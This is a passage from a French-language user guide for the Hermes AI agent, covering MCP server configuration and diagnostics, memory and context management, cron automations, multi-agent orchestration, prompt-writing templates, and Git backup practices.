      GITHUB_TOKEN: "${GITHUB_TOKEN}"
```

### FileSystem

```yaml
mcp_servers:
  filesystem:
    command: npx
    args:
      - "-y"
      - "@modelcontextprotocol/server-filesystem"
      - "/home/user/Documents"
      - "/home/user/Projects"
```

### PostgreSQL

```yaml
mcp_servers:
  postgres:
    command: npx
    args:
      - "-y"
      - "@modelcontextprotocol/server-postgres"
    env:
      DATABASE_URL: "${DATABASE_URL}"
```

### Slack

```yaml
mcp_servers:
  slack:
    command: npx
    args:
      - "-y"
      - "@modelcontextprotocol/server-slack"
    env:
      SLACK_BOT_TOKEN: "${SLACK_BOT_TOKEN}"
```

## 8.11 Vérifier qu'un MCP fonctionne

### Étape 1 : Vérifier la configuration

```bash
hermes config get mcp_servers
```

### Étape 2 : Lister les tools MCP disponibles

```bash
hermes mcp list
```

**Résultat attendu :**

```
Serveur: github
  Tools:
    - search_repos
    - create_pr
    - merge_pr
    - get_issue

Serveur: filesystem
  Tools:
    - read_file
    - write_file
    - list_directory
```

### Étape 3 : Tester un tool

```bash
hermes mcp call github search_repos --query "hermes"
```

**Résultat attendu :** Liste de dépôts trouvés.

### Étape 4 : Tester depuis le chat

```
hermes

> Liste mes outils MCP disponibles.
> Teste le tool github search_repos avec "hermes".
```

## 8.12 Diagnostic MCP

### Problème : Le serveur ne démarre pas

**Causes possibles :**

1. **Commande incorrecte**

   ```bash
   # Tester manuellement
   npx -y @modelcontextprotocol/server-github
   ```

2. **Variables d'environnement manquantes**

   ```bash
   echo $GITHUB_TOKEN  # Doit afficher une valeur
   ```

3. **Package non installé**

   ```bash
   npm install -g @modelcontextprotocol/server-github
   ```

4. **Logs d'erreur**
   ```bash
   hermes logs mcp
   ```

### Problème : Tools non détectés

**Causes possibles :**

1. **Serveur mal configuré**

   ```yaml
   # Vérifier la syntaxe YAML
   hermes config check
   ```

2. **Transport incorrect**

   ```yaml
   # Ajouter explicitement
   transport: stdio # ou http
   ```

3. **Server ne répond pas**
   ```bash
   # Tester en direct
   echo '{"jsonrpc":"2.0","id":1,"method":"tools/list"}' | npx -y @mcp/server-github
   ```

### Problème : Timeout

```yaml
mcp_servers:
  github:
    timeout: 60 # Augmenter le timeout (défaut: 30)
```

---

## 📝 RÉSUMÉ DU CHAPITRE 8

**MCP =** Protocole pour connecter Hermes à des services externes

**Composants :**

- **Client** — Hermes
- **Serveur** — Programme exposant tools/resources/prompts
- **Transport** — Stdio, HTTP, gRPC

**Configuration :**

```yaml
mcp_servers:
  github:
    command: npx
    args: ["-y", "@modelcontextprotocol/server-github"]
    env:
      GITHUB_TOKEN: "${GITHUB_TOKEN}"
```

**Commandes :**

- `hermes mcp list` — Lister les serveurs
- `hermes mcp call <server> <tool>` — Tester un tool

**Diagnostic :**

1. Vérifier la config
2. Tester manuellement
3. Vérifier les logs
4. Tester les variables d'environnement

---

# 9. MÉMOIRE ET CONTEXTE

## 9.1 Contexte de conversation

Le **contexte** est l'ensemble des informations que le LLM reçoit pour générer une réponse.

**Composition du contexte :**

```
┌─────────────────────────────────────────────────────────┐
│  CONTEXTE ENVOYÉ AU LLM                                 │
│                                                         │
│  1. System Prompt                                       │
│     • Instructions de base                              │
│     • Personality (SOUL.md)                             │
│     • Skills actifs                                     │
│                                                         │
│  2. Tools disponibles                                   │
│     • Liste des tools + schémas                         │
│     • Tools MCP                                         │
│                                                         │
│  3. Historique de la conversation                       │
│     • Messages précédents                               │
│     • Actions exécutées                                 │
│     • Résultats                                         │
│                                                         │
│  4. Mémoire utilisateur                                 │
│     • Préférences                                       │
│     • Informations persistantes                         │
│                                                         │
│  5. Contexte projet                                     │
│     • Fichiers @mentionnés                              │
│     • Variables d'environnement                         │
└─────────────────────────────────────────────────────────┘
```

## 9.2 Mémoire persistante

La **mémoire persistante** permet à Hermes de se souvenir entre les sessions.

**Types de mémoire :**

| Type            | Description                     | Durée                 |
| --------------- | ------------------------------- | --------------------- |
| **Court terme** | Conversation actuelle           | Session uniquement    |
| **Long terme**  | Profil utilisateur, préférences | Persistant            |
| **Procédurale** | Skills appris                   | Persistant            |
| **Sémantique**  | Résumés de sessions             | Persistant            |
| **Épisodique**  | Sessions complètes              | Limité (max_sessions) |

## 9.3 Historique

L'historique est stocké dans `~/.hermes/sessions/` :

```
sessions/
├── session-2026-08-29-001.db
├── session-2026-08-29-002.db
└── ...
```

**Gestion :**

- `max_sessions` dans `config.yaml` limite le nombre de sessions conservées
- Les anciennes sessions sont automatiquement supprimées
- Les sessions importantes peuvent être marquées comme "favorites"

## 9.4 Limites de contexte

### Problème

Les LLMs ont une **fenêtre de contexte limitée** :

| Modèle      | Contexte max   |
| ----------- | -------------- |
| GPT-4o      | 128K tokens    |
| Claude 3    | 200K tokens    |
| Llama 3     | 8K-128K tokens |
| Nous Hermes | 32K tokens     |

**1 token ≈ 4 caractères ≈ 0.75 mot**

### Conséquences

Si le contexte dépasse la limite :

1. **Troncature** — Les vieux messages sont coupés
2. **Perte d'information** — Détails importants perdus
3. **Confusion** — Le LLM oublie le début

## 9.5 Résumé et compression

### Résumé automatique

```yaml
memory:
  auto_summarize: true # Active le résumé auto
```

**Fonctionnement :**

1. Quand la conversation approche la limite, Hermes demande au LLM de résumer
2. Le résumé remplace les anciens messages
3. Le résumé est sauvegardé dans `memory/summaries/`

### Compression manuelle

Dans le chat :

```
/compress
```

Hermes va :

1. Résumer la conversation actuelle
2. Sauvegarder le résumé
3. Redémarrer avec un contexte propre

## 9.6 Récupération d'informations

### Recherche dans la mémoire

```bash
hermes memory search "sujet"
```

Ou dans le chat :

```
Rappelle-toi de ce qu'on a dit sur [sujet].
```

### Recherche plein texte (FTS5)

```yaml
memory:
  fts5_index: true # Active l'indexation FTS5
```

**Avantage :** Recherche rapide même dans des milliers de sessions.

## 9.7 Coût en tokens

### Calcul approximatif

```
System Prompt      : ~500 tokens
Skills actifs      : ~200 tokens/skill × N skills
Tools              : ~300 tokens
Historique         : ~10 tokens/message × N messages
Mémoire utilisateur: ~200 tokens
Contexte projet    : ~100 tokens/fichier × N fichiers
────────────────────────────────────────────────────
Total              : ~1500 + tokens avant même ta demande
```

### Optimisation

1. **Désactiver les skills inutiles**

   ```bash
   hermes skills disable <skill>
   ```

2. **Nettoyer l'historique**

   ```
   /new  # Nouvelle conversation
   ```

3. **Éviter les fichiers volumineux**
   - Mentionner seulement les fichiers nécessaires
   - Utiliser `@file` avec des sélecteurs

## 9.8 Bonnes pratiques pour conversations longues

### ✅ À faire

1. **Résumer périodiquement**

   ```
   /compress  # Tous les 50 messages environ
   ```

2. **Créer des checkpoints**

   ```
   Sauvegarde l'état actuel dans la mémoire.
   ```

3. **Segmenter les tâches complexes**

   ```
   /new  # Nouvelle conversation pour chaque sous-tâche
   ```

4. **Utiliser la mémoire persistante**
   ```
   Mémorise que je préfère Python à JavaScript.
   ```

### ❌ À éviter

1. **Garder trop de sessions**

   ```yaml
   memory:
     max_sessions: 50 # Pas 500
   ```

2. **Activer trop de skills**

   ```bash
   # Désactiver ceux non utilisés
   hermes skills disable <skill-inutile>
   ```

3. **Copier-coller des volumes énormes**
   - Préférer les fichiers référencés
   - Utiliser des extraits courts

4. **Oublier de compresser**
   - Surveiller l'usage : `/usage`

---

## 📝 RÉSUMÉ DU CHAPITRE 9

**Contexte =** Tout ce que le LLM reçoit pour répondre

**Mémoire persistante :**

- Profil utilisateur
- Skills appris
- Résumés de sessions
- Préférences

**Limites :**

- Fenêtre de contexte : 8K-200K tokens selon le modèle
- Au-delà : troncature, perte d'info

**Compression :**

- `/compress` — Manuel
- `auto_summarize: true` — Automatique

**Bonnes pratiques :**

- ✅ Résumer périodiquement
- ✅ Segmenter les tâches
- ✅ Utiliser la mémoire persistante
- ❌ Garder trop de sessions
- ❌ Activer trop de skills

---

# 10. AUTOMATISATIONS

## 10.1 Transformer Hermes en assistant autonome

Hermes peut exécuter des tâches **automatiquement** via le système **cron** intégré.

## 10.2 Exemples d'automatisations

### 📊 Surveillance

**Objectif :** Surveiller un service et notifier en cas de problème.

```yaml
# ~/.hermes/cron/jobs/
surveillance-api:
  schedule: "*/5 * * * *" # Toutes les 5 minutes
  prompt: |
    Vérifie si l'API https://api.monsite.com/health est opérationnelle.
    Si le statut n'est pas 200, envoie une notification Telegram.
  notify:
    - telegram
```

**Architecture :**

```
┌─────────────┐     ┌──────────────┐     ┌─────────────┐
│   Cron      │────▶│    Hermes    │────▶│  Notification│
│  (5 min)    │     │  (Healthcheck)│    │  (Telegram)  │
└─────────────┘     └──────────────┘     └─────────────┘
```

---

### 📑 Rapports périodiques

**Objectif :** Générer un rapport hebdomadaire.

```yaml
rapport-hebdo:
  schedule: "0 9 * * 1" # Lundi 9h
  prompt: |
    1. Liste les commits Git de la semaine
    2. Résume les PRs mergées
    3. Liste les issues fermées
    4. Génère un rapport Markdown
    5. Envoie par email à user@example.com
  output:
    file: ~/Documents/rapport-hebdo.md
    email: user@example.com
```

---

### 💾 Sauvegardes

**Objectif :** Sauvegarder automatiquement.

```yaml
sauvegarde-quotidienne:
  schedule: "0 2 * * *" # 2h du matin
  prompt: |
    1. Crée une archive de ~/Projects
    2. Copie sur le drive externe /mnt/backup
    3. Vérifie l'intégrité
    4. Nettoie les archives de plus de 30 jours
  notify:
    - telegram (seulement en cas d'erreur)
```

---

### 📰 Résumé d'actualité

**Objectif :** Recevoir les nouvelles chaque matin.

```yaml
news-matin:
  schedule: "30 7 * * *" # 7h30 tous les jours
  prompt: |
    1. Recherche les dernières nouvelles tech sur :
       - IA
       - Open Source
       - Cybersécurité
    2. Résume en 10 points
    3. Inclus les liens
    4. Envoie sur Telegram
  notify:
    - telegram
```

---

### 📁 Traitement de fichiers

**Objectif :** Organiser les téléchargements.

```yaml
organiser-downloads:
  schedule: "0 18 * * *" # 18h tous les jours
  prompt: |
    1. Liste ~/Downloads
    2. Déplace :
       - .pdf → ~/Documents/PDFs
       - .jpg, .png → ~/Pictures
       - .zip → ~/Archives
    3. Supprime les fichiers temporaires
    4. Reporte les fichiers inconnus
```

---

### 📈 Analyse de données

**Objectif :** Analyser les ventes quotidiennes.

```yaml
analyse-ventes:
  schedule: "0 8 * * *" # 8h tous les jours
  prompt: |
    1. Connecte-toi à la base PostgreSQL
    2. Requête : ventes des dernières 24h
    3. Calcule :
       - Total ventes
       - Produit le plus vendu
       - Revenu moyen
    4. Génère un graphique
    5. Envoie le rapport
  output:
    file: ~/Documents/ventes-quotidien.md
    graph: ~/Documents/ventes-graph.png
```

---

### 🔔 Notifications

**Objectif :**Notifier en cas d'événement.

```yaml
surveillance-prix:
  schedule: "0 */2 * * *" # Toutes les 2 heures
  prompt: |
    1. Vérifie le prix de BTC/USD sur Coinbase
    2. Si le prix < 50000 OU > 60000
    3. Envoie une notification Telegram avec le prix
```

---

### 💼 Automatisation professionnelle

**Objectif :** Synchroniser des données CRM.

```yaml
sync-crm:
  schedule: "0 */4 * * *" # Toutes les 4 heures
  prompt: |
    1. Récupère les nouveaux leads depuis l'API HubSpot
    2. Valide les données
    3. Insère dans la base PostgreSQL
    4. Envoie un email de bienvenue aux nouveaux leads
    5. Loggue dans ~/Logs/crm-sync.log
```

---

## 10.3 Configuration des automatisations

### Commandes cron

```bash
# Créer un job
hermes cron create "rapport-hebdo"

# Lister les jobs
hermes cron list

# Voir un job
hermes cron show rapport-hebdo

# Modifier un job
hermes cron edit rapport-hebdo

# Supprimer un job
hermes cron delete rapport-hebdo

# Activer/désactiver
hermes cron enable rapport-hebdo
hermes cron disable rapport-hebdo

# Voir les logs
hermes cron logs rapport-hebdo

# Tester un job (exécution immédiate)
hermes cron run rapport-hebdo
```

### Format cron

```
┌───────────── minute (0-59)
│ ┌───────────── heure (0-23)
│ │ ┌───────────── jour du mois (1-31)
│ │ │ ┌───────────── mois (1-12)
│ │ │ │ ┌───────────── jour de la semaine (0-6, 0=dimanche)
│ │ │ │ │
│ │ │ │ │
* * * * *
```

**Exemples :**

| Expression    | Signification               |
| ------------- | --------------------------- |
| `*/5 * * * *` | Toutes les 5 minutes        |
| `0 * * * *`   | Toutes les heures à :00     |
| `0 9 * * *`   | Tous les jours à 9h         |
| `0 9 * * 1-5` | Jours ouvrables à 9h        |
| `0 0 * * 0`   | Tous les dimanches à minuit |
| `30 14 1 * *` | 1er du mois à 14h30         |

---

## 10.4 Architecture recommandée

### Pour chaque type d'automatisation

#### Surveillance

```yaml
architecture:
  - cron: "*/5 * * * *"
  - hermes: healthcheck
  - tool: web_fetch ou execute_command
  - condition: if status != 200
  - action: notify (telegram/discord)
```

#### Rapports

```yaml
architecture:
  - cron: "0 9 * * 1"
  - hermes: collecte + analyse + rédaction
  - tools: git, github, jira (via MCP)
  - output: fichier Markdown + email
```

#### Traitement de fichiers

```yaml
architecture:
  - cron: "0 18 * * *"
  - hermes: classification + déplacement
  - tools: files (read, write, move)
  - logging: fichier de log
```

---

## 📝 RÉSUMÉ DU CHAPITRE 10

**Automatisations possibles :**

- Surveillance de services
- Rapports périodiques
- Sauvegardes
- Résumé d'actualité
- Traitement de fichiers
- Analyse de données
- Notifications
- Synchronisation

**Commandes cron :**

- `hermes cron create` — Créer
- `hermes cron list` — Lister
- `hermes cron run` — Tester

**Format cron :**

```
* * * * *
│ │ │ │ │
│ │ │ │ └─ Jour semaine (0-6)
│ │ │ └─── Mois (1-12)
│ │ └───── Jour du mois (1-31)
│ └─────── Heure (0-23)
└───────── Minute (0-59)
```

---

# 11. AGENTS SPÉCIALISÉS

## 11.1 Architecture multi-agent

Hermes peut orchestrer plusieurs **agents spécialisés** pour des tâches complexes.

```
┌─────────────────┐
│  Orchestrateur  │  ← Agent principal (toi + Hermes)
└────────┬────────┘
         │
         ├─────────────────┬─────────────────┬─────────────────┐
         ▼                 ▼                 ▼                 ▼
┌───────────────┐ ┌───────────────┐ ┌───────────────┐ ┌───────────────┐
│   Agent       │ │   Agent       │ │   Agent       │ │   Agent       │
│   Recherche   │ │   Développement│ │   Analyse     │ │   Documentation│
└───────────────┘ └───────────────┘ └───────────────┘ └───────────────┘
```

## 11.2 Quand une architecture multi-agent est utile

### ✅ Utile quand :

- **Tâches hétérogènes** — Besoin de compétences très différentes
- **Parallélisation** — Sous-tâches indépendantes exécutables en parallèle
- **Specialization** — Chaque agent a un skill set optimal
- **Isolation** — Contextes séparés pour éviter la confusion
- **Scale** — Volume de travail trop important pour un seul agent

### ❌ Inutilement complexe quand :

- **Tâche simple** — Un seul agent suffit
- **Fort couplage** — Les sous-tâches dépendent étroitement les unes des autres
- **Coût critique** — Chaque agent supplémentaire coûte des tokens
- **Latence importante** — Coordination ajoute du temps
- **Contexte partagé** — Tout le monde a besoin de tout savoir

## 11.3 Comment router une demande

### Méthode 1 : Routing manuel

```bash
# Tu décides quel agent utiliser
hermes --profile dev "Crée une API REST"
hermes --profile research "Recherche les meilleures pratiques"
hermes --profile docs "Documente l'API"
```

### Méthode 2 : Routing automatique via skill

```markdown
---
name: router-task
description: Route une tâche vers l'agent spécialisé approprié
trigger: /router, assigne, délègue
---

# Skill: Router de tâches

## Matrice de routing

| Type de demande | Agent         | Profile    |
| --------------- | ------------- | ---------- |
| Code, dev, bug  | DevAgent      | `dev`      |
| Recherche, info | ResearchAgent | `research` |
| Rédaction, doc  | DocAgent      | `docs`     |
| Analyse, data   | AnalystAgent  | `analyst`  |

## Procédure

1. Classifier la demande
2. Sélectionner l'agent approprié
3. Transférer avec le contexte complet
4. Attendre le résultat
5. Synthétiser pour l'utilisateur
```

### Méthode 3 : Sous-agents programmatiques

```python
# Script Python utilisant Hermes comme bibliothèque
from hermes import Agent

# Créer des agents spécialisés
dev_agent = Agent(profile="dev", skills=["coding", "testing"])
research_agent = Agent(profile="research", skills=["web_search", "analysis"])
doc_agent = Agent(profile="docs", skills=["documentation", "markdown"])

# Orchestration
async def traiter_projet(demande):
    # Parallélisation
    results = await asyncio.gather(
        dev_agent.analyser(demande),
        research_agent.rechercher(demande),
        doc_agent.preparer_structure(demande)
    )

    # Synthèse
    return synthesizer.fusionner(results)
```

## 11.4 Éviter le travail dupliqué

### Problème

```
Agent A ──┐
          ├──→ Même tâche exécutée 2x → Waste de tokens
Agent B ──┘
```

### Solution : Coordination explicite

```yaml
# Configuration d'orchestration
orchestration:
  coordination:
    enabled: true
    shared_state: ~/.hermes/orchestrator/state.json
    lock_timeout: 300 # 5 minutes
```

### Pattern : Blackboard

```
┌─────────────────────────────────────────────────────────┐
│                    BLACKBOARD                           │
│  (État partagé accessible par tous les agents)          │
│                                                         │
│  Tâches en cours :                                      │
│  - Agent A: "Recherche IA" (depuis 2min)                │
│  - Agent B: "Code API" (depuis 5min)                    │
│                                                         │
│  Tâches terminées :                                     │
│  - Agent C: "Documentation" → Résultats dans /docs      │
└─────────────────────────────────────────────────────────┘
         ▲              ▲              ▲
         │              │              │
    Agent A        Agent B        Agent C
    (Lit)          (Lit/Écrit)    (Écrit)
```

## 11.5 Limiter les coûts et tokens

### Stratégies

| Stratégie               | Description                                         | Économie       |
| ----------------------- | --------------------------------------------------- | -------------- |
| **Modèles adaptés**     | Utiliser des modèles légers pour les tâches simples | 50-90%         |
| **Contexte minimal**    | Envoyer seulement le contexte nécessaire            | 30-50%         |
| **Parallélisation**     | Exécuter en parallèle plutôt qu'en séquence         | 20-40% (temps) |
| **Cache des résultats** | Ne pas refaire ce qui a déjà été fait               | Variable       |
| **Compression**         | Résumer les communications inter-agents             | 40-60%         |

### Configuration d'optimisation

```yaml
orchestration:
  cost_optimization:
    use_light_models_for: [classification, routing, validation]
    use_heavy_models_for: [reasoning, code_review, analysis]
    cache_results: true
    cache_ttl: 3600 # 1 heure
    compress_inter_agent: true
    max_context_tokens: 10000
```

---

# 12. PROMPTS EFFICACES

## 12.1 Guide de rédaction de prompts

### Structure d'un bon prompt

```
┌─────────────────────────────────────────────────────────┐
│  PROMPT OPTIMAL                                         │
│                                                         │
│  1. CONTEXTE                                            │
│     "Je travaille sur un projet de..."                  │
│                                                         │
│  2. OBJECTIF                                            │
│     "Je veux accomplir..."                              │
│                                                         │
│  3. CONTRAINTES                                         │
│     "Avec les limitations suivantes..."                 │
│                                                         │
│  4. PÉRIMÈTRE                                           │
│     "Uniquement sur..."                                 │
│                                                         │
│  5. CRITÈRES D'ACCEPTATION                              │
│     "Le résultat doit..."                               │
│                                                         │
│  6. PREUVES ATTENDUES                                   │
│     "Fournis comme preuve..."                           │
└─────────────────────────────────────────────────────────┘
```

## 12.2 Comparaisons

### ❌ Mauvais prompt

```
"Code une API."
```

**Problèmes :**

- ❌ Pas de contexte
- ❌ Objectif flou
- ❌ Pas de contraintes
- ❌ Critères de succès inexistants
- ❌ Preuves non spécifiées

---

### ✅ Bon prompt

```
CONTEXTE :
Je développe une application de gestion de tâches en Python avec FastAPI.

OBJECTIF :
Créer une API REST pour gérer des tâches (CRUD complet).

CONTRAINTES :
- Python 3.11+
- FastAPI
- SQLAlchemy pour la DB
- Pydantic pour la validation
- Tests avec pytest
- Couverture de tests > 80%

PÉRIMÈTRE :
- Uniquement le backend (pas de frontend)
- Endpoints : GET/POST/PUT/DELETE /tasks
- Authentification JWT (squelette uniquement)

CRITÈRES D'ACCEPTATION :
- Code fonctionnel et testé
- Documentation OpenAPI générée
- Structure de projet conforme aux bonnes pratiques
- Pas de warnings de type (mypy clean)

PREUVES ATTENDUES :
- Arborescence des fichiers
- Code des fichiers principaux
- Résultats des tests (pytest --cov)
- URL de la docs OpenAPI
```

## 12.3 Exemples par domaine

### Développement

#### ❌ Mauvais

```
"Fix le bug."
```

#### ✅ Bon

```
CONTEXTE :
Application React/TypeScript. Le composant UserProfile ne se met pas à jour après modification.

OBJECTIF :
Diagnostiquer et corriger le bug de mise à jour.

CONTRAINTES :
- Ne pas casser les tests existants
- Utiliser React hooks (pas de class components)
- Conserver la signature des props

PÉRIMÈTRE :
- Fichier : src/components/UserProfile.tsx
- Uniquement le bug de mise à jour (pas de refactoring)

CRITÈRES D'ACCEPTATION :
- Le composant se met à jour après un setState
- Tests passants
- Pas de regression

PREUVES ATTENDUES :
- Explication de la cause racine
- Diff des modifications
- Résultat des tests
```

---

### Recherche

#### ❌ Mauvais

```
"Trouve des infos sur l'IA."
```

#### ✅ Bon

```
CONTEXTE :
Je rédige un article sur l'état de l'IA générative en 2026.

OBJECTIF :
Rechercher les développements majeurs des 6 derniers mois.

CONTRAINTES :
- Sources fiables uniquement (papers, blogs officiels, news reconnues)
- Pas de rumeurs ou de spéculations
- Privilégier les sources primaires

PÉRIMÈTRE :
- Période : Janvier 2026 - Août 2026
- Domaines : LLMs, image generation, video generation
- Entreprises : OpenAI, Anthropic, Google, Meta, Nous Research

CRITÈRES D'ACCEPTATION :
- 10-15 développements majeurs
- Pour chaque : date, source, impact
- Organisation chronologique

PREUVES ATTENDUES :
- Tableau récapitulatif
- Liens vers les sources
- Résumé exécutif (200 mots)
```

---

### Diagnostic

#### ❌ Mauvais

```
"Ça marche pas."
```

#### ✅ Bon

```
CONTEXTE :
Application Node.js qui plante en production avec "Out of memory".

OBJECTIF :
Diagnostiquer la cause de la fuite de mémoire.

CONTRAINTES :
- Accès logs uniquement (pas d'accès direct au serveur)
- Application ne peut pas être arrêtée en journée
- Environment : Docker, 2GB RAM limit

PÉRIMÈTRE :
- Logs disponibles : ~/logs/app.log (dernières 48h)
- Code : dépôt GitHub privé (accès fourni)

CRITÈRES D'ACCEPTATION :
- Cause racine identifiée avec certitude > 80%
- Preuves issues des logs
- Recommandations de fix prioritaires

PREUVES ATTENDUES :
- Analyse des logs (extraits pertinents)
- Graphique de consommation mémoire (si données disponibles)
- Liste des suspects avec niveau de confiance
- Plan de correction étape par étape
```

---

### Automatisation

#### ❌ Mauvais

```
"Automatise la sauvegarde."
```

#### ✅ Bon

```
CONTEXTE :
Serveur Ubuntu 22.04 avec base PostgreSQL 15.

OBJECTIF :
Créer une automatisation de sauvegarde quotidienne.

CONTRAINTES :
- Backup chiffré (AES-256)
- Stockage : local + S3
- Rétention : 7 jours local, 30 jours S3
- Notification Telegram en cas d'échec
- Impact minimal sur les performances

PÉRIMÈTRE :
- Base : production_db (50GB)
- Chemin local : /var/backups/postgres
- Bucket S3 : mon-backup-bucket

CRITÈRES D'ACCEPTATION :
- Script bash ou job cron Hermes
- Chiffrement validé
- Tests de restauration documentés
- Logs de sauvegarde consultables

PREUVES ATTENDUES :
- Script complet
- Configuration cron
- Procédure de restauration
- Test de restauration (screenshots)
```

---

### Analyse

#### ❌ Mauvais

```
"Analyse ces données."
```

#### ✅ Bon

```
CONTEXTE :
Dataset de ventes e-commerce (1 an, 100k lignes).

OBJECTIF :
Identifier les tendances et anomalies.

CONTRAINTES :
- Python avec pandas
- Visualisations avec matplotlib/seaborn
- Export des graphiques en PNG

PÉRIMÈTRE :
- Fichier : ~/data/ventes-2025.csv
- Colonnes : date, produit, catégorie, prix, quantité, client

CRITÈRES D'ACCEPTATION :
- Tendances saisonnières identifiées
- Top 10 produits par catégorie
- Anomalies détectées (> 2σ)
- Recommandations business

PREUVES ATTENDUES :
- Notebook Jupyter complet
- 5-10 visualisations clés
- Rapport Markdown (500-1000 mots)
- Dataset nettoyé
```

---

### Documentation

#### ❌ Mauvais

```
"Documente le projet."
```

#### ✅ Bon

```
CONTEXTE :
Bibliothèque Python pour l'authentification OAuth2.

OBJECTIF :
Rédiger la documentation utilisateur.

CONTRAINTES :
- Format : Markdown
- Style : concis, exemples abondants
- Niveau : débutant à intermédiaire

PÉRIMÈTRE :
- README.md principal
- Guide d'installation
- Guide d'usage (5 cas courants)
- FAQ (10 questions fréquentes)

CRITÈRES D'ACCEPTATION :
- README < 100 lignes avec liens vers guides
- Installation : Linux, macOS, Windows
- Usage : 5 exemples copy-paste fonctionnels
- FAQ : questions réelles basées sur GitHub Issues

PREUVES ATTENDUES :
- Fichiers Markdown complets
- Validation des exemples (tests exécutables)
- Liens internes vérifiés
```

---

### Configuration système

#### ❌ Mauvais

```
"Configure le serveur."
```

#### ✅ Bon

```
CONTEXTE :
Serveur Ubuntu 24.04 vierge, IP publique, domaine example.com.

OBJECTIF :
Configuration sécurisée pour hébergement web.

CONTRAINTES :
- HTTPS obligatoire (Let's Encrypt)
- Firewall (UFW)
- Fail2ban
- Pas de root login SSH
- Backup automatique

PÉRIMÈTRE :
- Nginx comme reverse proxy
- Docker + Docker Compose
- Applications : Nextcloud, Vaultwarden

CRITÈRES D'ACCEPTATION :
- SSL A+ sur SSL Labs
- SSH sécurisé (key-only, port non-standard)
- Firewall : seuls les ports nécessaires ouverts
- Backups : quotidiens, testés

PREUVES ATTENDUES :
- Scripts de configuration
- Output des commandes de validation
- Screenshots SSL Labs
- Procédure de restauration
```

## 12.4 Définir les éléments clés

### Objectif

**Définition :** Ce que tu veux accomplir, en une phrase claire.

**Template :**

```
OBJECTIF : [Verbe d'action] + [quoi] + [pour qui/pour quoi]
```

**Exemples :**

- ✅ "Créer une API REST pour gérer des utilisateurs"
- ✅ "Diagnostiquer le bug de performance"
- ✅ "Rechercher les meilleures pratiques CI/CD"

---

### Contexte

**Définition :** Informations background nécessaires pour comprendre la situation.

**Template :**

```
CONTEXTE :
- Projet : [description]
- Stack : [technologies]
- État actuel : [où en êtes-vous]
- Historique : [ce qui a été tenté]
```

---

### Contraintes

**Définition :** Limitations à respecter absolument.

**Types de contraintes :**

- **Techniques** : "Python 3.11+", "PostgreSQL uniquement"
- **Business** : "Budget < $100/mois", "RGPD compliant"
- **Temporelles** : "Déploiement avant vendredi"
- **Ressources** : "2GB RAM max", "1 CPU core"

---

### Périmètre

**Définition :** Délimitation de ce qui est INCLUS et EXCLUS.

**Template :**

```
PÉRIMÈTRE :
INCLUS :
- [élément 1]
- [élément 2]

EXCLUS :
- [élément 3]
- [élément 4]
```

---

### Critères d'acceptation

**Définition :** Conditions mesurables pour considérer le travail comme terminé.

**Template SMART :**

- **S**pécifique
- **M**esurable
- **A**tteignable
- **R**éaliste
- **T**emporellement défini

**Exemples :**

- ✅ "Tests passants avec couverture > 80%"
- ✅ "Temps de réponse < 200ms pour 95% des requêtes"
- ✅ "Documentation validée par 3 utilisateurs tests"

---

### Preuves attendues

**Définition :** Artifacts concrets à fournir comme preuve du travail accompli.

**Types de preuves :**

- **Code** : Fichiers, diffs, liens GitHub
- **Tests** : Output de pytest, coverage report
- **Docs** : Fichiers Markdown, URLs déployées
- **Screenshots** : UI, logs, outputs
- **Metrics** : Performance, coût, temps

---

## 📝 RÉSUMÉ DU CHAPITRE 12

**Structure d'un bon prompt :**

1. Contexte
2. Objectif
3. Contraintes
4. Périmètre
5. Critères d'acceptation
6. Preuves attendues

**Règles d'or :**

- ✅ Être spécifique et concret
- ✅ Fournir le contexte nécessaire
- ✅ Définir des critères mesurables
- ✅ Spécifier les preuves attendues
- ❌ Éviter le flou et l'ambiguïté

---

# 13. GIT ET SAUVEGARDE

## 13.1 Maintenir Hermes avec Git

### Dépôt upstream vs personnel

```
┌─────────────────────────────────────────────────────────┐
│  GitHub/NousResearch/hermes-agent                      │
│  (Upstream officiel — tu ne modifies pas)               │
└─────────────────────────────────────────────────────────┘
                         │
                         │ fork
                         ▼
┌─────────────────────────────────────────────────────────┐
│  GitHub/ton-pseudo/hermes-agent                        │
│  (Ton fork — pour contributions ou personnalisation)    │
└─────────────────────────────────────────────────────────┘
```

### Structure de branches recommandée

```
main          ← Toujours stable, synchronisé avec upstream
│
├── feature/   ← Nouvelles fonctionnalités
│   ├── feature/mcp-custom
│   └── feature/new-skill
│
├── fix/       ← Corrections de bugs
│   └── fix/tool-timeout
│
└── config/    ← Ta configuration personnelle
    └── config/perso
```

## 13.2 Configuration Git

### Initialisation

```bash
# Dans HERMES_HOME
cd ~/.hermes

# Initialiser Git (si pas déjà fait)
git init

# Ajouter upstream
git remote add upstream https://github.com/NousResearch/hermes-agent.git

# Vérifier
git remote -v
```

### .gitignore recommandé

```bash
# ~/.hermes/.gitignore

# Secrets
.env
**/*.key
**/*.pem
**/tokens/

# Données sensibles
sessions/
memory/user_profile.db
memory/summaries/

# Logs
logs/
*.log

# Backup
backup/

# Gateway tokens
gateway/

# Build artifacts
__pycache__/
*.pyc
.pytest_cache/
.coverage
htmlcov/

# IDE
.vscode/
.idea/
*.swp
*.swo

# OS
.DS_Store
Thumbs.db

# Config locale (optionnel — à versionner si partagée)
# config.yaml
```

## 13.3 Stratégie de commits

### Messages de commit conventionnels

```bash
# Configuration
git commit -m "config: activer MCP GitHub"
git commit -m "config: augmenter timeout shell à 120s"

# Skills
git commit -m "skill: ajouter k8s-deploy v1.0"
git commit -m "skill(k8s): améliorer gestion des erreurs"

# Outils
git commit -m "tools: configurer approval dangerous"

# Documentation
git commit -m "docs: ajouter guide d'installation"

# Fix
git commit -m "fix: corriger timeout MCP postgres"
```

### Fréquence des commits

| Type de changement     | Fréquence                      |
| ---------------------- | ------------------------------ |
| Config majeure         | Après chaque changement validé |
| Skill nouveau/modified | Après test réussi              |
| Documentation          | Régulièrement (hebdo)          |
| Backup                 | Automatique (hermes backup)    |

## 13.4 Sauvegardes

### Sauvegarde Hermes native

```bash
# Sauvegarde complète (inclut secrets)
hermes backup

# Résultat : ~/.hermes/backup/hermes-backup-YYYY-MM-DD.tar.gz
```

**Contenu de la sauvegarde :**

- ✅ `.env` (secrets)
- ✅ `config.yaml`
- ✅ `SOUL.md`
- ✅ `sessions/`
- ✅ `memory/`
- ✅ `cron/jobs.db`
- ✅ `gateway/`

### Sauvegarde externe

```bash
# Copie vers un drive externe
cp ~/.hermes/backup/*.tar.gz /mnt/backup-drive/hermes/

# Copie vers cloud (ex: rclone vers S3)
rclone cp ~/.hermes/backup/ remote:hermes-backups/

# Chiffrement avant envoi cloud
